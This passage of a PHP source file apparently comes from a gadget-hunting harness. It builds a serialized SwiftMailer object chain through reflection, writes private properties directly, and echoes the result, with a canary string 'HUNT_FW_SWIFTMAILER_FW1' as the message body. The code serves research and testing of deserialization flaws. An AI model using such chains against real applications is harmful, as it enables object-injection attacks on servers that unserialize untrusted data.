setp($v258, "charset", "utf-8");
setp($v258, "datas", "");
setp($v258, "datasSize", 0);
setp($v258, "map", null);
setp($v258, "mapType", 0);
setp($v258, "charCount", 0);
setp($v258, "currentPos", 0);
setp($v257, "charStream", $v258);
setp($v257, "filter", null);
setp($v256, "encoder", $v257);
$v269 = (new \ReflectionClass('Swift_Encoder_Rfc2231Encoder'))->newInstanceWithoutConstructor();
$v269->__props = ["\x00Swift_Encoder_Rfc2231Encoder\x00charStream"];
$v270 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v270->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v270, "charReader", null);
setp($v270, "charReaderFactory", $v14);
setp($v270, "charset", "utf-8");
setp($v270, "datas", "");
setp($v270, "datasSize", 0);
setp($v270, "map", null);
setp($v270, "mapType", 0);
setp($v270, "charCount", 0);
setp($v270, "currentPos", 0);
setp($v269, "charStream", $v270);
setp($v256, "paramEncoder", $v269);
setp($v256, "emailValidator", $v34);
setp($v256, "charset", "utf-8");
$v282 = (new \ReflectionClass('Swift_AddressEncoder_IdnAddressEncoder'))->newInstanceWithoutConstructor();
$v282->__props = [];
setp($v256, "addressEncoder", $v282);
setp($v255, "factory", $v256);
setp($v255, "headers", []);
setp($v255, "order", []);
setp($v255, "required", []);
setp($v255, "charset", "utf-8");
setp($v217, "headers", $v255);
setp($v217, "body", "HUNT_FW_SWIFTMAILER_FW1\x0A");
$v288 = (new \ReflectionClass('Swift_Mime_ContentEncoder_PlainContentEncoder'))->newInstanceWithoutConstructor();
$v288->__props = ["\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00name", "\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00canonical"];
setp($v288, "name", "7bit");
setp($v288, "canonical", true);
setp($v217, "encoder", $v288);
setp($v217, "idGenerator", $v181);
setp($v217, "boundary", null);
setp($v217, "compositeRanges", ["multipart/mixed" => [0 => 16, 1 => 256], "multipart/alternative" => [0 => 256, 1 => 4096], "multipart/related" => [0 => 4096, 1 => 65536]]);
setp($v217, "compoundLevelFilters", [69632 => [4096 => ["text/plain" => 4096, "text/html" => 65536]]]);
$v308 = (new \ReflectionClass('Swift_KeyCache_NullKeyCache'))->newInstanceWithoutConstructor();
$v308->__props = [];
setp($v217, "cache", $v308);
setp($v217, "immediateChildren", []);
setp($v217, "children", []);
setp($v217, "maxLineLength", 78);
setp($v217, "alternativePartOrder", ["text/plain" => 1, "text/html" => 2, "multipart/related" => 3]);
setp($v217, "id", "c78785ba163bd878b31a217cc2c955bf@swift.generated");
setp($v217, "cacheKey", "k");
setp($v217, "userContentType", "text/plain");
setp($v217, "nestingLevel_2", 4096);
setp($v1, "cacheKey", $v217);
setp($v1, "userContentType", "text/plain");
setp($v1, "nestingLevel_2", 4096);

echo hunt_ws($v1);
}
